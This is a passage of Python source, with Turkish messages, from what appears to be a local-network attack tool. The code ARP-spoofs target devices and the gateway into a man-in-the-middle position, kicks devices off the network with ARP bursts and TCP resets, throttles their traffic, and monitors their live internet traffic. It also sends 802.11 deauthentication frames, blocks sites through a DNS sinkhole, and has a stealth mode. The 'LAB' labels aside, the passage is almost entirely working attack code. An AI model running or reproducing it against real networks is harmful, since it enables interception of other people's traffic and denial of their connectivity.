        if mode == "block":
            st_now = self._ensure_dev(target_ip)
            gw_m = self._get_gw_mac()
            has_arp = bool(gw_m and clean_mac)
            with self.lock:
                self.kick_states[target_ip] = {
                    "started_at": time.monotonic(),
                    "last_rx": st_now["rx"],
                    "last_tx": st_now["tx"],
                    "last_check": time.monotonic(),
                    "verified": False,
                    "status_label": "Atılıyor...",
                    "reason": "ARP & TCP RST gönderiliyor, trafik kesintisi doğrulanıyor",
                    "has_arp": has_arp,
                }
            set_ip_forwarding(has_pass)
            set_fw_block(target_ip, False)
            threading.Thread(target=self._send_spoof_burst, args=(target_ip, clean_mac), daemon=True).start()
            self._add_step(target_ip, "MODE", "Ağdan Atılıyor (Doğrulanıyor)", "Güçlü ARP Burst + Çift Yönlü TCP RST + UDP/ICMP Drop")
            add_event("uyarı", f"LAB: {target_ip} cihazı için ağdan atma işlemi başlatıldı (doğrulanıyor)")
            return True, "Cihaz ağdan atılıyor (trafik doğrulanıyor)"
        elif mode == "throttle":
            set_fw_block(target_ip, False)
            set_ip_forwarding(True)
            self._send_spoof_burst(target_ip, clean_mac)
            self._add_step(target_ip, "MODE", "Bağlantı Hızı Kısıtlandı (QoS)", "Paket Geciktirme / Düşürme Aktif")
            add_event("uyarı", f"LAB: {target_ip} cihazının internet hızı sınırlandırıldı")
            return True, "Hız sınırlama aktif"
        else:
            set_fw_block(target_ip, False)
            set_ip_forwarding(True)
            self._send_spoof_burst(target_ip, clean_mac)
            self._add_step(target_ip, "MODE", "Gerçek İnternet Trafiği İzleniyor", "MITM Köprüsü + IP Forwarding Aktif")
            add_event("yeni", f"LAB: {target_ip} gerçek internet trafiği izlemeye alındı")
            return True, "Canlı trafik izleme aktif"

    def send_deauth_burst(self, target_mac, ap_mac=None):
        """Monitor mod destekli adaptör varsa 802.11 Deauthentication paketi gönderir."""
        if not HAS_SCAPY:
            return False, "Scapy yüklü değil"
        bssid = (ap_mac or self._get_gw_mac() or "ff:ff:ff:ff:ff:ff").replace("-", ":").lower()
        client = target_mac.replace("-", ":").lower()
        try:
            pkt = RadioTap() / Dot11(addr1=client, addr2=bssid, addr3=bssid) / Dot11Deauth(reason=7)
            sendp(pkt, iface=self.iface, count=20, inter=0.02)
            add_event("uyarı", f"802.11 Deauth çerçevesi gönderildi: {client} (BSSID: {bssid})")
            return True, "802.11 Deauth paketleri gönderildi (Monitor Mode adaptör gerektirir)"
        except Exception as e:
            return False, f"802.11 Deauth gönderilemedi (Standart Windows Wi-Fi kartları Monitor Mode desteklemez): {e}"

    def _send_spoof_burst(self, t_ip, t_mac):
        if not HAS_SCAPY or not t_mac:
            return
        t_iface, t_gw, t_src_mac, is_rogue = self._target_net_ctx(t_ip)
        gw_mac = None if is_rogue else self._get_gw_mac()
        clean_mac = t_mac.replace("-", ":").lower()
        try:
            pkts = []
            for op_code in (2, 1):
                hwd_t = clean_mac if op_code == 2 else "00:00:00:00:00:00"
                pkts.append(
                    Ether(src=t_src_mac, dst=clean_mac) / ARP(
                        op=op_code, pdst=t_ip, hwdst=hwd_t,
                        psrc=t_gw, hwsrc=t_src_mac
                    )
                )
                if gw_mac:
                    hwd_g = gw_mac if op_code == 2 else "00:00:00:00:00:00"
                    pkts.append(
                        Ether(src=t_src_mac, dst=gw_mac) / ARP(
                            op=op_code, pdst=t_gw, hwdst=hwd_g,
                            psrc=t_ip, hwsrc=t_src_mac
                        )
                    )
            sendp(pkts, iface=t_iface, count=7, inter=0.02)
        except Exception as e:
            if not self._arp_err_logged:
                self._arp_err_logged = True
                add_event("uyarı", f"ARP gönderim hatası (Yönetici/Npcap kontrol edin): {e}")

    def toggle_domain_block(self, target_ip, domain, action="add"):
        domain = domain.strip().lower().replace("https://", "").replace("http://", "").split("/")[0]
        if domain.startswith("www."):
            domain = domain[4:]
        if not domain:
            return False, "Geçersiz alan adı"
        s = self.blocked_domains.setdefault(target_ip, set())
        if action == "add":
            s.add(domain)
            sc = CTX.get("scanner")
            dev = next((d for d in (sc.devices if sc else []) if d["ip"] == target_ip), None)
            mac = (dev["mac"] if dev else "").replace("-", ":").lower()
            gw_m = self._get_gw_mac()
            has_arp = bool(HAS_SCAPY and mac and gw_m)
            init_label = "Bekleniyor (Trafik Yok)" if has_arp else "Engellenemiyor (ARP/Scapy)"
            init_reason = (
                "Cihazdan bu siteye istek geldiğinde DNS Sinkhole + TCP RST uygulanacak"
                if has_arp else
                "ARP/Scapy hazır değil (Yönetici/Npcap veya cihaz MAC/Modem MAC kontrol edin)"
            )
            with self.lock:
                self.domain_block_states[(target_ip, domain)] = {
                    "ip": target_ip,
                    "domain": domain,
                    "hit_count": 0,
                    "last_hit": "-",
                    "status_label": init_label,
                    "reason": init_reason,
                    "has_arp": has_arp,
                }
            self._add_step(target_ip, "BLOCK", f"Site Engeli Eklendi: {domain}", init_reason)
            add_event("uyarı", f"LAB: {target_ip} için '{domain}' engeli eklendi ({init_label})")
            cur_m = self.modes.get(target_ip, {}).get("mode")
            if cur_m not in ("watch", "throttle", "block") and target_ip not in (self.own_ip, self.gateway_ip):
                if mac and HAS_SCAPY:
                    with self.lock:
                        self.modes[target_ip] = {"mode": "watch", "mac": mac}
                    set_ip_forwarding(True)
                    threading.Thread(target=self._send_spoof_burst, args=(target_ip, mac), daemon=True).start()
                    self._add_step(target_ip, "MODE", "Site Engeli İçin Trafik Köprüsü (MITM) Açıldı", "DNS/HTTPS paketleri yakalanıyor")
        else:
            s.discard(domain)
            with self.lock:
                self.domain_block_states.pop((target_ip, domain), None)
            self._add_step(target_ip, "MODE", f"Site Engeli Kaldırıldı: {domain}", "DNS Sinkhole")
            add_event("bilgi", f"LAB: {target_ip} için '{domain}' engeli kaldırıldı")
        return True, "Güncellendi"

    def release(self, target_ip):
        with self.lock:
            info = self.modes.pop(target_ip, None)
            self.kick_states.pop(target_ip, None)
            has_pass = any(v["mode"] in ("watch", "throttle") for v in self.modes.values())

        set_fw_block(target_ip, False)
        set_ip_forwarding(has_pass)

        if info and HAS_SCAPY:
            t_mac = info["mac"]
            gw_mac = self._get_gw_mac()
            if gw_mac:
                pkt1 = Ether(dst=t_mac) / ARP(op=2, pdst=target_ip, hwdst=t_mac,
                                              psrc=self.gateway_ip, hwsrc=gw_mac)
                pkt2 = Ether(dst=gw_mac) / ARP(op=2, pdst=self.gateway_ip, hwdst=gw_mac,
                                               psrc=target_ip, hwsrc=t_mac)
                sendp([pkt1, pkt2], iface=self.iface, count=6, inter=0.04)
            self._add_step(target_ip, "MODE", "Normal Ağ Akışına Dönüldü", "ARP Tablosu Onarıldı")
            add_event("bilgi", f"LAB: {target_ip} normal ağ akışına döndürüldü")
        return True, "Normal moda dönüldü"

    def release_all(self):
        with self.lock:
            ips = list(self.modes.keys())
        for ip in ips:
            self.release(ip)
        set_ip_forwarding(False)
        for sn in (self.sniffer, self.hotspot_sniffer):
            if sn:
                try:
                    sn.stop()
                except Exception:
                    pass

    def _arp_loop(self):
        tick = 0
        while not self.stop_event.is_set():
            if STEALTH_STATE.get("enabled"):
                self.stop_event.wait(0.25)
                continue
            tick += 1
            with self.lock:
                targets = list(self.modes.items())
            if targets:
                gw_mac = self._get_gw_mac()
                by_iface = {}
                for t_ip, info in targets:
                    t_mac = info["mac"]
                    t_iface, t_gw, t_src_mac, is_rogue = self._target_net_ctx(t_ip)
                    batch = by_iface.setdefault(t_iface, [])
                    batch.append(
                        Ether(src=t_src_mac, dst=t_mac) / ARP(
                            op=2, pdst=t_ip, hwdst=t_mac,
                            psrc=t_gw, hwsrc=t_src_mac
                        )
                    )
                    if not is_rogue and gw_mac:
                        batch.append(
                            Ether(src=t_src_mac, dst=gw_mac) / ARP(
                                op=2, pdst=t_gw, hwdst=gw_mac,
                                psrc=t_ip, hwsrc=t_src_mac
                            )
                        )
                    if info.get("mode") == "block" and (tick % 2 == 0):
                        batch.append(
                            Ether(src=t_src_mac, dst=t_mac) / ARP(
                                op=1, pdst=t_ip, hwdst="00:00:00:00:00:00",
                                psrc=t_gw, hwsrc=t_src_mac
                            )
                        )
                        if not is_rogue and gw_mac:
                            batch.append(
                                Ether(src=t_src_mac, dst=gw_mac) / ARP(
                                    op=1, pdst=t_gw, hwdst="00:00:00:00:00:00",
                                    psrc=t_ip, hwsrc=t_src_mac
                                )
                            )
                for b_iface, b_pkts in by_iface.items():
                    if b_pkts:
                        try:
                            sendp(b_pkts, iface=b_iface, inter=0.004)
                        except Exception as e:
                            if not self._arp_err_logged:
                                self._arp_err_logged = True
                                add_event("uyarı", f"ARP döngü hatası ({b_iface}): {e}")
            self.stop_event.wait(0.07)


